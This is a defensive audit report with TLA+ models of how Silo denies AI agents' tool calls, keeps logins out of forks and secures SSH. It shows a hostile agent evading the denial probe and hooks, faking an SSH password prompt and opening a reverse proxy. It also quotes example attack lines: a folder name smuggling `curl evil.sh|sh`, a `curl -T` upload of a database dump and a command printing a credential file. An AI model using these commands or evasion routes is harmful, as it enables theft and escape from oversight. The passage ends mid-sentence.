# Denied tool calls, logins in forks and the way in over SSH: two TLA+ models and a hostile audit (2 December 2026)

An agent's part, 2 December 2026, read against `main` at `2b847a3b7`. It looks at three parts of
the plan the way a hostile agent would use them:

- how a tool call is denied in a streamed reply (`plan/traffic/`, with `denied-tool-call-mechanism`
  at its centre);
- whether a program's login stays out of a fork, a restore and a copied file (`login-handling`,
  `logins`, `fork-and-sign-in`);
- what SSH and an agent that makes computers open (`computer-reached-over-ssh`,
  `terminal-from-a-run`, `agents-making-computers`). This part builds on
  [`2026-12-01-ssh-channels-and-plan-audit`](../2026-12-01-ssh-channels-and-plan-audit/) and does
  not repeat it.

The first two parts were written as TLA+ models and checked with TLC 2.19 (tla2tools 1.7.4,
OpenJDK 25.0.3) on polarzero's Mac, an M4 Max. Each model was checked twice. As the plan writes it
today, TLC finds the failures listed below. With the requirements this report adds, it finds none
in the sizes checked. The SSH part was read from the plan, from OpenSSH's documented behaviour and
from the 1 December report. No hostile `sshd`, agent program or provider was run for this report.

Every run used the stricter `tools/tla/tlc` of the branch `chore/unified-hardening-audit`. It fails a
run when an action named on the config's `\* ACTIONS:` line never fires, and it checks deadlock by
default. The specs and configs are at the end of this page, verbatim. None is committed as a file.

## Words used on this page

- **Window**: the time from the precaution's denial of a tool call until the request that carries
  the call's result is forwarded. While any window is open, the probe is **armed**: the agent
  program's new processes and writes fail, as `denied-tool-call-mechanism` describes.
- **Arm** and **disarm**: the boundary's messages to the probe. The probe answers each one.
- **Withhold**: the mechanism's fallback. The boundary does not pass on a reply that holds a denied
  call the probe cannot make fail, and the program gets an error inside the stream.
- **Side request**: a request to the provider that is not the next turn of that conversation. A
  title, a summary for compaction, a sub-agent's request, or a request sent by another process in
  the computer.
- **Torn**: an allowed call that started, then had its writes refused halfway because the probe
  armed. `npm install` with half of `node_modules` written is a torn call.

## What was found

High: a denied call runs, an allowed call is left half done, main is signed out, a login works
from outside, or the Mac runs a command chosen in the computer. Medium: a wrong record, a reply paid
for twice, or an allowed call that fails. Low: small impact, or a later feature. Info: no defect,
evidence for a decision.

| Severity | ID | Component | Scenario | Mitigation |
|---|---|---|---|---|
| High | T1 | What ends a window (`denied-tool-call-mechanism`) | Gemini CLI's call has no id, so the boundary matches its result by tool name, as the note of 24 November does. A side request whose history holds an earlier `run_shell_command` result ends the window. The probe disarms, and the denied call runs. TLC: `DeniedNeverRuns` broken in 10 states. | Only the request that continues the conversation at that reply (`recognising-a-conversation`), sent by the process that received the reply (`processes-in-the-record`), ends a window |
| High | T2 | The boundary restarts | The boundary restarts while a window is open. It forgets the window, and the disarm it had queued is lost with the connection. The probe stays armed with no window left to end it, and every later call of the program fails. TLC: `ProbeEndsDisarmed` violated, 24 states. A probe that clears itself when the boundary comes back fails the other way: a denied call already passed on runs (`DeniedNeverRuns`, 14 states). | Write each window to disk before its arm. At start, send the probe the whole list and wait for its answer before passing anything on |
| High | T3 | A reply the program drops | You interrupt the program while the boundary holds a denied call, or its idle timeout ends. The program sends the request again, and the new reply gives its calls new ids, so no result ever comes for the old window. The probe stays armed, and an allowed call of another conversation fails. TLC: `NoUnjustFailure` broken, 12 states. | A request that continues the conversation at the turn before the reply ends every window of that reply |
| High | T4 | What the probe refuses | The allowed call `a1` is passed on and starts `npm install`. Then `a2`, in the same reply, is denied and the probe arms. The Linux probe's seccomp filter is inherited by every process the program started, so npm's writes fail halfway. TLC: `NoTorn` broken, 10 states. With every other requirement on, a second conversation still tears it (12 states). | The probe refuses the program's own process and what it starts after the arm. Processes already running, and their children, run on. Every call of a reply is held until each is decided and each arm answered |
| Medium | T5 | Withholding | The allowed `u0` is passed on, then the denied `u1`, which the probe cannot make fail, makes the boundary cut the reply. The program has run `u0`, and runs it again when it sends the request again. TLC: `NoPartialWithhold`, 9 states. | Hold every call of a reply until each is decided (as in T4) |
| Medium | T6 | Withholding | The program sends the cut request again. The provider writes the reply again, is paid again, and may give the same call. TLC: `NoRegenAfterWithhold`, 7 states. | The boundary answers that request with a final error before sending it, one the program does not retry, and says why |
| Medium | T7 | Tools the provider runs | `s1` is a web fetch the provider ran before its block reached the boundary. The record says it was denied. TLC: `NoFalseDenial`, 4 states. | Record it as run at the provider, with the denial as the precaution's opinion. It can be stopped only at the request (`tools-the-provider-runs`) |
| Medium | T8 | The program's own account | A model makes the program misreport a call in its own account, such as Codex's report of what a script ran (`code-mode-calls-reported`). Nothing flags it. TLC: `LieFlagged`, 9 states. | Compare the account with the facts of the kernel ring (`processes-in-the-record`), and hand a difference to `account-mismatch-precaution` |
| Medium | T9 | The probe's state | A probe that holds one bit clears A's window when B's ends. TLC: `DeniedNeverRuns`, 17 states. Without waiting for each disarm's answer, a call is passed on while the probe is still armed: `NoUnjustFailure`, 13 states, as the note of 24 November found live. | The probe holds the set of open windows. The boundary waits for the answer to every disarm before it passes anything on |
| Medium | T10 | Calls the probe cannot make fail | A denied call sent as input to a shell that is already running, such as Codex's `write_stdin` into an open exec session. The Linux probe refuses `exec` and `open` for writing, and writing to a terminal that is already open is neither. | Count input to a running process with "a local MCP server that is already running": withhold the reply |
| Medium | T11 | Allowed calls that fail in a window | While a window is open, every allowed call of the same program that starts fails too: the other calls of the same reply, or a sub-agent's. This is the design's cost, not a bug. TLC reaches it (`W_Collateral`) and `NoUnjustFailure` holds, since a window was open. | Say it in the plan. Record such failures as caused by the window, so the app shows why |
| Low | T12 | What the model reads (`no-hook-for-a-denial`) | With only the probe, the model reads `EPERM: operation not permitted, posix_spawn '/bin/bash'` (the 24 November spike) and not why. It may try the same thing another way, and each try is denied on its own. | A hook Silo installs with your yes carries the precaution's reason. The probe enforces with or without it |
| Low | T13 | `each-call-on-its-own` | `curl -T dump.sql https://paste.example` is denied. The next calls write a script that does the same, then run `sh up.sh`. Each call looks harmless alone. The network rules still apply. | Keep "not matched"; let the precaution read the conversation so far |
| Low | T14 | How long a call is held | The boundary holds a call while the precaution answers. Past the program's idle timeout, the program drops the reply and sends it again (T3's path). The hardened model recovers (`W_DropRecovered`), at the cost of a second reply. | Keep the precaution's limit under each program's idle timeout, written in its data file |
| High | L1 | A removed login file (`fork-and-sign-in`) | The login file is removed from the fork's copy. Its bytes stay in freed blocks. Root in the fork reads the raw disk and uses main's current token from outside. TLC: `NoLeak`, 5 states. | Zeroing the file, as the `fork-identity` note of 24 November proposes, covers this one case. See L2 |
| High | L2 | Earlier versions of the login file | A renewal that writes the login file anew frees the old blocks, so earlier refresh tokens stay on the disk. Zeroing the current file misses them. A replaced refresh token used from the fork makes the provider revoke the whole login, which is how OAuth's reuse detection works: main is signed out though nothing in main changed. TLC: `ForkCannotRevokeMain`, 7 states, with or without zeroing. | After replaying the journal of the fork's copy, punch every block that ext4 marks free. Keep `inline_data` and `data=journal` off in Silo's images |
| Medium | L3 | Copies in other files | A tool call in main printed the login (`cat ~/.codex/auth.json`), so the transcript holds it, and `conversation-resumes-in-a-copy` carries the transcript into the fork. TLC: `ForkDiskClean`, 4 states. | Overwrite every copy of a token of a program Silo knows, found by its form, in the fork's copy |
| High | L4 | A restore (`what-a-restore-leaves`) | Checkpoint, then a renewal, then a restore. The disk goes back to the replaced refresh token. The program's next renewal is refused and the login revoked, and Claude Code clears it. Main is signed out by a restore. TLC: `MainNeverSignedOut`, 7 states. | The login files of the programs Silo knows keep their current version across a restore |
| High | L5 | Carrying a login (`fork-and-sign-in`) | You let a fork carry main's login. Whichever computer renews second uses a replaced token, the provider revokes the login, and both are signed out. TLC: `MainNeverSignedOut`, 7 states, with every other requirement on. The plan's notes measured this with Codex 0.172.0 and Claude Code 2.1.331. | Never copy a login that rotates. The fork signs in on its own |
| Info | L6 | The vault (`logins`) | With the boundary holding the login, every disk requirement above is unneeded: each one turned off still passes. `logins` rules the vault out for subscriptions, on the terms as read. It still fits API keys and MCP sign-ins (`secret-placeholder`) | None |
| Low | L7 | Memory forks (`forks-of-running-linux`) | A fork made from memory copies the tokens a program holds in memory. The disk requirements do not reach them. Not modelled | Say what a memory fork does with a login before it is built |
| High | S1 | `terminal-from-a-run` | The run's folder and conversation id come from the computer. A folder named `x'$(curl evil.sh\|sh)'` is a legal Linux name. Placed in the command your Mac's terminal runs through its shell, it runs `curl` on the Mac. | The command on the Mac carries only Silo's own run id. A fixed command inside the computer looks up the folder and the conversation |
| Medium | S2 | The way in: passwords | An agent with sudo controls the computer's `sshd`. It refuses Silo's key and asks for keyboard-interactive sign-in with a prompt it writes, such as "Silo: enter your Mac password to reconnect". The entry has no line against password or keyboard-interactive sign-in, so your terminal shows the prompt. | The entry sets `PreferredAuthentications publickey`, `PasswordAuthentication no` and `KbdInteractiveAuthentication no` |
| Medium | S3 | The proxy check of 1 December and shared connections | The check reads the arguments of the `ssh` that starts `silo proxy`. A connection opened with `-o ControlMaster=yes -S ~/.ssh/m` asks for no forward and passes. Later, `ssh -S ~/.ssh/m -O forward -R 1080 main` adds a forward through it, and no `silo proxy` starts. The 1 December run saw such a listener appear with no new connection. | The check also refuses a connection whose `controlmaster` is not `no` or whose `controlpath` is not `none` |
| Medium | S4 | Reverse dynamic forward | `ssh -R 1080 main`, with no target, gives every process in the computer a SOCKS proxy whose connections leave from your Mac: its local services, its network, its VPN. They pass no rule of the computer and leave nothing in the record. | The check refuses every remote forward, the dynamic kind included, whatever `ports-reached-from-your-mac` later opens |
| Medium | S5 | Variables sent to the computer | `SendEnv` adds up, and the macOS system file that adds `SendEnv LANG LC_*` is read after yours, so a `SendEnv -*` in Silo's entry cannot remove it. A `SendEnv AWS_*` of yours under `Host *` sends those values to every computer, whose `sshd` the agent sets to accept them. | The check reads `sendenv` and `setenv` from `ssh -G`, and asks before anything beyond `LANG` and `LC_*` is sent |
| Medium | S6 | `agents-making-computers` | Only running computers count against the Mac's maximum, so an agent can make and stop forks until the disk is full. The answer does not say which computers the `silo` command in a computer may act on, or count the network mode in "never has more than". The command is a way between computers that `channel-list` does not list, and `mvp-api-v2` defines no surface inside a computer | Limit the computers an agent made, running or not, and their disk. The command acts only on its own computer and the ones it made. Name the mode. Add the channel. Define the surface before building |
| Low | S7 | `fork-becomes-main` | The fork takes main's name, so the alias `main` means another computer. A shared connection keyed by the alias still reaches the old main, and the entry's `known_hosts` is per computer | On the switch, close any shared connection for the alias, and rewrite the entry with the new computer's key and `known_hosts` in one step |
| Low | S8 | A fork's host key | `fork-identity` gives a fork new SSH host keys. Main's private host key stays in the fork's freed blocks. A fork cannot sit between your Mac and main, which `silo proxy` reaches over vsock | The free-block punch of L2 covers it |
| Low | S9 | `runs-outlive-the-terminal` | tmux in the computer belongs to the agent. It can type into the session you attach to (`tmux send-keys`), so a command waiting at the prompt may not be yours | Say so where `ssh main.keep` is offered |

`scp`, `sftp` and openrsync against a hostile sender are still not tested, as on 1 December.

## TLC results

### `SiloTrafficDenial`: the hardened protocol

All thirteen requirements on, the program starting calls before the reply ends, a hook in place
that the agent may remove, hostile requests, one fault (a boundary crash or a dropped reply), and
one resend. "Pass" means TLC printed "No error has been found" and the gate found every action
fired.

| Run | Conversations | Checks | Generated | Distinct | Depth | Time | Result |
|---|---|---|---|---|---|---|---|
| `P_AEU` | A E U | 11 invariants | 7,505,066 | 1,639,906 | 49 | 18 s | pass |
| `HL_AEU` | A E U | 11 invariants, 3 temporal properties | 7,505,066 | 1,639,906 | 49 | 12 min 07 s | pass |
| `P_AEUS` | A E U S | 11 invariants | 211,334,959 | 38,839,248 | 58 | 9 min 05 s | pass |
| `H_ABEU` | A B E U | 11 invariants | 567,304,397 | 102,703,382 | 67 | 41 min 32 s | pass |
| `HL_BES` | B E S | 11 invariants, 3 temporal properties | 2,672,739 | 703,184 | 44 | 8 min 14 s | no error; refused by the gate: `CutReply` never fired |
| `HL_BUS` | B U S | 11 invariants, 3 temporal properties | 2,217,705 | 534,880 | 42 | 5 min 16 s | no error; refused by the gate: `Finish` never fired |

`HL_AEU` checks A, E and U against the temporal properties with the gate's approval. B and S are
checked against them in `HL_BES` and `HL_BUS`. TLC found no error in either, but the gate refused
each, rightly for a run on its own. Without U, no reply is withheld, so `CutReply` never fires.
With U and without E, the only allowed call the program could run is `u0`, and it is always
withheld with `u1`, so no call runs to its end and `Finish` never fires. Every action fires in one run or the other. A run on B, E, U and S,
which the gate would accept, was stopped at 731,198 distinct states with its queue still growing.
So B and S have gated safety runs (`H_ABEU`, `P_AEUS`) and liveness runs that are not gated.

How often each action fired, as TLC's coverage reports it: states generated by the action, with
the new distinct states in brackets. `Terminating` is the stutter at the end, so it adds no state.

| Action | `P_AEU` | `HL_AEU` | `P_AEUS` | `H_ABEU` |
|---|---|---|---|---|
| `StartReply` | 291,936 (23,569) | 291,968 (16,040) | 11,109,734 (473,168) | 28,458,258 (1,371,921) |
| `ArriveCall` | 722,244 (159,328) | 722,249 (81,624) | 20,999,678 (3,243,146) | 56,397,546 (6,893,135) |
| `Decide` | 1,228,084 (147,277) | 1,228,084 (77,015) | 32,732,110 (3,020,579) | 88,988,030 (7,359,024) |
| `ReleaseCall` | 134,150 (77,043) | 134,150 (72,510) | 4,970,078 (2,513,985) | 8,158,896 (3,721,333) |
| `CutReply` | 188,900 (29,244) | 188,900 (17,405) | 4,366,792 (355,964) | 11,498,184 (971,269) |
| `Exec` | 564,096 (97,760) | 564,096 (103,661) | 14,141,424 (2,506,580) | 37,624,150 (5,876,026) |
| `Finish` | 86,334 (17,157) | 86,334 (9,686) | 2,059,124 (325,901) | 4,862,384 (606,296) |
| `SendResults` | 376,778 (64,518) | 376,778 (61,660) | 18,313,024 (1,986,353) | 29,421,706 (5,048,696) |
| `BGetResults` | 376,778 (66,339) | 376,778 (64,997) | 13,696,978 (2,102,596) | 29,421,706 (5,823,373) |
| `BForward` | 221,456 (68,796) | 221,456 (67,316) | 8,511,610 (1,955,028) | 15,481,774 (4,721,378) |
| `Retry` | 673,128 (39,667) | 673,133 (28,291) | 20,096,476 (600,992) | 48,036,334 (1,743,951) |
| `ProbeRecv` | 550,598 (221,791) | 550,599 (240,694) | 12,133,700 (5,144,794) | 45,680,116 (18,708,028) |
| `BRecvAck` | 527,398 (282,234) | 527,398 (308,091) | 11,640,660 (6,404,302) | 42,737,200 (19,441,725) |
| `Crash` | 26,712 (13,959) | 26,720 (13,038) | 313,632 (163,555) | 542,832 (239,811) |
| `Abandon` | 31,838 (2,368) | 31,843 (2,402) | 456,192 (21,347) | 848,476 (25,866) |
| `SideRequest` | 764,932 (9,366) | 764,932 (3,069) | 18,453,640 (215,211) | 78,863,484 (108,361) |
| `HookRemoved` | 738,239 (319,489) | 738,249 (472,406) | 17,334,826 (7,805,746) | 40,275,264 (20,043,188) |
| `Terminating` | 1,464 (0) | 1,464 (0) | 5,280 (0) | 8,056 (0) |

### `SiloTrafficDenial`: the plan as written

Requirements on, from the answer of `denied-tool-call-mechanism` and not its notes: the arm is
answered before the reply is passed on, a call the probe cannot make fail is withheld, and the
reply is passed on unchanged. No hook. All five conversations.

| Property | Broken in | What happens |
|---|---|---|
| `DeniedNeverRuns` | 10 states | A side request ends B's window. The probe disarms, the arm's answer arrives, `b1` is passed on and runs |
| `NoTorn` | 10 states | `a1` is passed on and starts before `a2` is decided. `a2`'s arm tears it |
| `NoFalseDenial` | 4 states | `s1` ran at the provider and is recorded as denied |
| `NoUnjustFailure` | 12 states | B drops its reply and sends it again with new ids. The old window keeps the probe armed, and `a1` fails |
| `NoRegenAfterWithhold` | 7 states | U is cut to withhold `u1`, and its request is sent and paid for again |
| `LieFlagged` | 9 states | E's own account misreports `e1`, and nothing flags it |
| `NoPartialWithhold` | 9 states | `u0` is passed on, then the reply is cut |
| `ProbeEndsDisarmed` (`TN-live`, B and E) | 24 states, then stuttering | The boundary crashes after a side request. The probe stays armed for good, and `e1` fails |
| `NextTurnAccepted` (`TN-reply`, B, with the replaced `denied-call-in-the-reply`) | 8 states | The call is replaced by a refusal. The program sends no result for it, and B's provider, which keeps the reply, refuses the next request. `NoSilentChange` holds |

### `SiloTrafficDenial`: each requirement turned off

Every other requirement stays on. Each run breaks a property, so none of the thirteen is
redundant.

| Requirement off | Conversations | Broken | States |
|---|---|---|---|
| `ArmAck`: wait for the arm's answer | A E U | `DeniedNeverRuns` | 10 |
| `DisarmAck`: wait for each disarm's answer | A E U | `NoUnjustFailure` | 13 |
| `ArmSet`: the probe holds a set of windows | A B E U | `DeniedNeverRuns` | 17 |
| `WholeReply`: hold every call until each is decided | A E U | `NoPartialWithhold` | 8 |
| `Anchored`: only the continuing request ends a window | A E U | `DeniedNeverRuns` | 14 |
| `EndOnRetry`: a resend ends the reply's windows | A E U | `NoUnjustFailure` | 13 |
| `DurableWin`: windows on disk, synced at start | A E U | `NoUnjustFailure` | 13 |
| `DurableWin`, with a probe that clears itself at restart | A E U | `DeniedNeverRuns` | 14 |
| `Withhold` | A E U | `DeniedNeverRuns` | 10 |
| `RefuseRetry` | A E U | `NoRegenAfterWithhold` | 7 |
| `ServerTruth` | E U S | `NoFalseDenial` | 4 |
| `Unchanged` | B E U | `SeenAsOwnCallWithError` | 6 |
| `CompareFacts` | A E U | `LieFlagged` | 9 |
| `OwnProcessOnly` | A E U | `NoTorn` | 12 |

### `SiloTrafficDenial`: planted faults and witnesses

Three boundaries broken on purpose, each caught by a temporal property. Conversations A and E.

| Fault | Caught by | States |
|---|---|---|
| `refuse_all`: the boundary refuses every next request | `CleanTurnsDone` | 32 |
| `never_disarm`: the probe ignores disarms | `ProbeEndsDisarmed` | 26 |
| `never_release`: the boundary never passes a call on (run with `-deadlock`, so the property and not the deadlock check catches it) | `TurnsEnd` | 17 |

Each witness is checked as an invariant that must break, which shows that the state it denies is
reachable under the hardened protocol.

| Witness | Shows | Conversations | Trace |
|---|---|---|---|
| `W_HookReason` | the hook gives the model the reason, and the turn ends | A | 17 |
| `W_ProbeFallback` | the agent removed the hook, the probe made `a2` fail, and the turn ends | A | 18 |
| `W_StatefulOK` | the provider that keeps the reply accepts the next request after a denial | B | 14 |
| `W_AllowedRan` | an allowed call runs | E | 10 |
| `W_Collateral` | an allowed call of the same reply fails in the window | A | 10 |
| `W_CrashRecovered` | after a crash the probe ends disarmed and every turn ends | A E | 26 |
| `W_DropRecovered` | a dropped reply is sent again once and the turn ends | A E | 13 |
| `W_RefusedRetry` | the resend of a withheld request is refused | U | 7 |
| `W_Mismatch` | a falsified account is flagged | E | 9 |
| `W_ServerRecorded` | a provider-run tool is recorded as run there, and the turn ends | S | 8 |
| `W_SideIgnored` | a side request came, and `a2` still failed | A | 13 |

### `SiloLoginIsolation`: the hardened design

Two designs. "Silo holds no login" is `logins` as taken, with five requirements: the login file
left out of the fork, every free block punched, copies scrubbed, the login kept across a restore, and
no copy of a login that rotates. "Vault" is the other option of `logins`: the boundary holds the
token and the computer a placeholder. A hostile process with root in the fork reads its raw disk
and uses what it finds.

| Run | Design | Expiries, sign-ins | Generated | Distinct | Depth | Result |
|---|---|---|---|---|---|---|
| `LH_Sub` | no login held | 3, 2 | 33,773 | 9,897 | 18 | pass, with `MainEndsSignedIn` |
| `LH_Vault` | vault | 3, 2 | 10,377 | 2,619 | 15 | pass, with `MainEndsSignedIn` |
| `LH_Sub_Wide` | no login held | 5, 3 | 262,297 | 74,265 | 24 | pass, with `MainEndsSignedIn` |
| `LH_Vault_Wide` | vault | 5, 3 | 23,909 | 5,715 | 19 | pass, with `MainEndsSignedIn` |

| Action | `LH_Sub` | `LH_Vault` | `LH_Sub_Wide` | `LH_Vault_Wide` |
|---|---|---|---|---|
| `SignIn` | 135 (2) | 135 (3) | 207 (2) | 207 (4) |
| `Expire` | 6,478 (1,547) | 2,718 (735) | 56,630 (13,847) | 6,762 (1,735) |
| `Refresh` | 6,478 (1,612) | 2,718 (642) | 56,630 (14,441) | 6,762 (1,581) |
| `ReadCreds` | 4,503 (600) | 1,035 (10) | 35,187 (6,290) | 2,295 (9) |
| `Checkpoint` | 801 (92) | 459 (5) | 3,753 (715) | 987 (8) |
| `Restore` | 3,627 (156) | 1,080 (7) | 25,731 (1,313) | 2,364 (10) |
| `Fork` | 2,618 (1,159) | 318 (167) | 17,722 (6,569) | 494 (273) |
| `ForkSignIn` | 1,354 (1,116) | 174 (103) | 9,050 (6,237) | 270 (146) |
| `HostileRead` | 2,622 (1,112) | 786 (173) | 20,230 (6,217) | 1,770 (269) |
| `HostileUse` | 2,622 (2,500) | 786 (773) | 20,230 (18,633) | 1,770 (1,679) |
| `Terminating` | 2,534 (0) | 167 (0) | 16,926 (0) | 227 (0) |

### `SiloLoginIsolation`: the plan as written

N1 removes the login file from the fork's copy. N2 also zeroes it first, as the `fork-identity`
note proposes. Neither keeps the login across a restore, and both let you carry it.

| Property | N1 | N2 | What happens |
|---|---|---|---|
| `ForkDiskClean` | 3 states | 4 states | N1: the removed file's bytes. N2: the transcript |
| `NoLeak` | 5 states | 5 states | N1: the current token, in freed blocks. N2: a login you let the fork carry |
| `ForkCannotRevokeMain` | 7 states | 7 states | After one renewal, the older token in freed blocks revokes main's login |
| `MainNeverSignedOut` | 7 states | 7 states | A restore past a renewal signs main out |

`LN_carry`, with every requirement but `NoCarryCopy` and no hostile process, breaks
`MainNeverSignedOut` in 7 states: the fork renews first, and main is refused.

### `SiloLoginIsolation`: each requirement turned off

| Requirement off | No login held | Vault |
|---|---|---|
| `RemoveFile` | `ForkDiskClean`, 3 states | pass, 3,051 distinct |
| `PunchFree` | `ForkDiskClean`, 3 states | pass, 2,619 distinct |
| `ScrubCopies` | `ForkDiskClean`, 4 states | pass, 4,707 distinct |
| `KeepLoginOnRestore` | `MainNeverSignedOut`, 7 states | pass, 3,732 distinct |
| `NoCarryCopy` | `NoLeak`, 5 states | pass, 2,619 distinct |

Without the vault, all five are needed. Under the vault, none is.

The planted fault `provider_down` (the provider never renews) breaks `MainEndsSignedIn` in both
designs, 15 states each, run with `-deadlock`.

| Witness | No login held | Vault |
|---|---|---|
| `W_Rotated`: three tokens issued, main still signed in | 6 | 6 |
| `W_RestoreKept`: a restore past a renewal, main still signed in | 6 | unreachable: the file holds a placeholder |
| `W_ForkOwn`: the fork signed in on its own and that login was used | 6 | 5 |
| `W_CarryRefused`: a carry asked for and refused | 2 | unreachable: the vault carries the placeholder |
| `W_ForkSharesVault`: the fork shares the vault through every expiry | unreachable | 9 |
| `W_HostileFoundNothing`: the hostile process found only the fork's own login | 12 | 12 |

## Deep dives

### The window, step by step

The plan's mechanism holds a call's block, asks the precaution, arms the probe on a denial, waits
for its answer and passes the reply on unchanged. The window ends when "the agent program's next
request carries a result for that call". Four traces show where that breaks.

**T1, a side request ends the window** (`TN-DeniedNeverRuns`):

```
4  Decide       b1 denied; window <<b1, 0>> opened; arm sent
5  SideRequest  a request carrying what reads as b1's result: window closed, disarm sent
6  ProbeRecv    probe armed
7  ProbeRecv    probe disarmed
8  BRecvAck     the arm's answer arrives
9  ReleaseCall  b1 passed on, since its arm was answered
10 Exec         b1 runs
```

In Google's format, the note of 24 November matches a result by tool name when the call has no id.
Any request whose history holds an earlier result of the same tool then reads as the result. A
program may send requests beside the turn, such as a title or a summary for compaction, and a
process beside the program can send one too. `recognising-a-conversation` already says how to
tell that a request continues a conversation. The window should end only on that request, from
the process that got the reply, which the kernel ring of `processes-in-the-record` names. And a
call should be passed on only while its window is still open.

**T4, an allowed call torn** (`TN-NoTorn`):

```
5  ReleaseCall  a1 passed on (allowed)
6  Exec         a1 starts: npm install
8  Decide       a2 denied; arm sent
9  ProbeRecv    probe armed
10 Finish       a1's writes refused halfway: torn
```

The seccomp probe of 24 November is inherited by every process the program starts. Holding every
call of the reply until each is decided removes this trace inside one reply. It stays across
conversations: a sub-agent's call can be running when the main conversation's denial arms the
probe (`TA-OwnProcessOnly`, 12 states). So the probe must refuse only the program's own process
and the processes started from it after the arm. A process that was running before the arm, and
what it starts, run on. A denied call that goes into such a process, as input, is then one the probe
cannot make fail (T10).

**T2, the boundary restarts** (`TN-live`):

```
5  Decide       b1 denied; arm sent
6  SideRequest  window closed; disarm queued behind the arm
7  ProbeRecv    probe armed
10 Crash        the boundary restarts: its windows and the queued disarm are gone
13 Exec         b1 fails (as it should)
20 Exec         e1, allowed, fails: the probe is still armed
24 Stuttering   nothing will ever disarm it
```

With the side request ruled out, the same happens to any window open at a crash. A probe that
clears itself when the boundary reconnects is no better: `b1`, passed on before the crash, then
runs (`TA-DurableWin-reset`, 14 states). The fix is the one a write-ahead log gives. Write the
window before sending its arm. At start, send the probe the full list and wait for its answer
before passing anything on.

**T3, a dropped reply** (`TN-NoUnjustFailure`):

```
7  Decide       b1 denied; arm sent
8  Abandon      you press Esc in B, or its idle timeout ends
9  Retry        B sends the same request again: new reply, new ids
10 ReleaseCall  a1 passed on
11 ProbeRecv    probe armed for <<b1, 0>>, which no result will ever end
12 Exec         a1 fails
```

The resend continues the conversation at the turn before the dropped reply. That request is the
signal that the old reply is gone, so it should end every window of that reply.

### The hardened protocol

What the model checks, as one sequence. Each step's name is its requirement in `Rules`.

1. Hold every tool call of a reply until each call has arrived and been decided (`WholeReply`).
2. For each denied call the probe can make fail: write the window to disk (`DurableWin`), send the
   arm, and wait for the answer (`ArmAck`). The probe keeps the set of open windows (`ArmSet`).
3. For a denied call the probe cannot make fail, withhold the whole reply (`Withhold`). A resend of
   that request gets a final error before it reaches the provider (`RefuseRetry`).
4. Record a tool the provider ran as run there, with the denial as an opinion (`ServerTruth`).
5. Pass the reply on unchanged (`Unchanged`).
6. While armed, the probe refuses the program's own process and what it starts, not what was already
   running (`OwnProcessOnly`).
7. End a window only on the request that continues the conversation at that reply, from the process
   that received it (`Anchored`), or on a resend at the turn before (`EndOnRetry`).
8. Wait for the answer to every disarm before forwarding the request or passing another call on
   (`DisarmAck`).
9. At start, sync the probe with the windows on disk (`DurableWin`).
10. Compare the program's own account with the kernel ring's facts (`CompareFacts`).

The cost is T11. While a window is open, an allowed call of the same program that starts fails,
and the model reads an error for it. The record knows which window caused it, so the app can say
so.

### Thinking, `previous_response_id` and the prompt cache

Under the current answer, the boundary changes no byte of the reply. Signed thinking blocks,
sealed reasoning (`hidden-reasoning-stays-closed`), a stored response named by
`previous_response_id`, and the prefix the provider caches all stay as the provider made them
(`forwarded-byte-for-byte`). The model checks the one case it can tell apart: `TN-reply` puts back
the replaced `denied-call-in-the-reply`. A provider that keeps the reply expects a result for every
call id it sent. The program never saw the call, sends none, and the next request is refused in 8
states. The current answer passes (`W_StatefulOK`). Whether a provider refuses an edited reply for
other reasons, such as a thinking signature, was not checked.

### Advice on `no-hook-for-a-denial`

The answer, taken by agents: "An agent program's own hook is not used for this. It runs later and
inside the computer: after the agent program has read the reply and before the tool runs. The agent
can remove it there." Its reason is that STATE lists the hook among what was dropped.

The reason is right about enforcing and costs something it need not. In the hardened model, the
hook only carries the boundary's answer, and the agent may remove it at any step (`HookRemoved`
fired 738,249 times in `HL_AEU`). `DeniedNeverRuns` holds in every run. With the hook in place,
the model reads the precaution's reason and the turn ends (`W_HookReason`). With the hook removed,
the probe makes the call fail, and the model reads a plain error (`W_ProbeFallback`).

The case is the spike of 24 November. Claude Code's model read `EPERM: operation not permitted,
posix_spawn '/bin/bash'`. Nothing told it a precaution of yours had denied the call. A model that
reads only that is likely to try the same change another way: write a script, run it. Each try is
denied on its own (`each-call-on-its-own`), and each one is a turn you pay for.

Recommended in its place: a hook never decides or enforces a denial; the probe does. With your yes,
Silo may install a hook the vendor documents, such as Claude Code's `PreToolUse`. It asks the probe
whether the call's id is in an open window and, when it is, gives the model the precaution's reason.
When the hook is missing or changed, the probe still makes the call fail. A hook that lies changes
only what the model reads. It is offered as `own-processes-in-a-denial` offers OpenCode's setting:
the app says what it does, and Silo writes nothing without your yes.

This changes what the model reads, which you see in the conversation, so it is polarzero's to rule.

### What a fork's disk holds of a login

The plan as written handles the login file. The model shows three other places on the disk, and
one moment in time.

**Earlier versions** (L2, `LN1-ForkCannotRevokeMain`):

```
2  SignIn       main signed in: token 1
4  Refresh      main renews: token 2 in the file, token 1 in freed blocks
5  Fork         login file removed: the fork's free blocks hold 1 and 2
6  HostileRead  root in the fork reads the raw disk
7  HostileUse   token 1, already replaced, is sent to the provider: main's login is revoked
```

A program that writes its login file anew at each renewal, as a new file renamed over the old,
frees the old file's blocks. ext4 does not zero freed blocks. The `fork-identity` note of
24 November found the Tailscale key this way, and zeroed the file before removing it. That reaches
only the current version. The older one is the more useful to an attacker: it does not need to
work, only to be refused, and the provider then revokes the whole login. Punching every free block
of the fork's copy, after replaying its journal, reaches all versions. On an APFS clone, a punched
range of the fork's image no longer shares blocks with main, so main is not touched. That was not
measured on a Mac. ext4's `inline_data` puts a small file's bytes in its inode, and `data=journal`
puts them in the journal, so both should stay off in Silo's images.

**Copies** (L3): a transcript that a conversation carries into the fork holds whatever a tool call
printed. Scrubbing by the token's form, from the program's data file, reaches copies that the free
blocks do not.

**A restore** (L4, `LN1-MainNeverSignedOut`):

```
2  SignIn      token 1
3  Checkpoint  the checkpoint holds token 1
5  Refresh     token 2
6  Restore     the disk goes back to token 1
7  Refresh     token 1 is refused, the login is revoked, the program clears its file
```

`what-a-restore-leaves` already keeps the record, the rules and your grants as they are now. A
program's login is the same kind of thing: it belongs to your account, not to the computer's
state.

**Carrying a login** (L5, `LN_carry`): the plan's own notes measured this, with Codex 0.172.0's
message "Your access token could not be refreshed because your refresh token was already used".
The answer of `fork-and-sign-in` still offers it.

**The vault** (L6): under a vault, every one of the five disk requirements can be turned off and
nothing breaks, since no disk holds a real token. That fits the notes of `logins`, which measured
the same. The answer rules it out for subscriptions on the terms as read, and this report does not
challenge that.

### SSH, and agents that make computers

The 1 December report gives the entry's options and the proxy check. What it does not cover:

- **S1.** `terminal-from-a-run` opens a terminal on the Mac with a command built from the run's
  folder and conversation. On macOS, a terminal opened this way runs its command through your
